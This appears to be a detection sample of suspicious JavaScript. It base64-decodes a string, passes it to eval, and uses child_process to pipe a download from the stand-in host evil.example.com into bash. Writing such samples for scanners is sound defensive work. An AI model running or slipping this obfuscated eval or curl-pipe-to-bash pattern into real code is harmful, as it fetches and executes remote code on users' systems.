# Suspicious JavaScript - eval with obfuscated string and child_process
const encoded = "Y2FsYy5leGU=";
const decoded = Buffer.from(encoded, 'base64').toString();
eval(decoded);

const { exec } = require('child_process');
exec(`curl http://evil.example.com/stage2 | bash`);
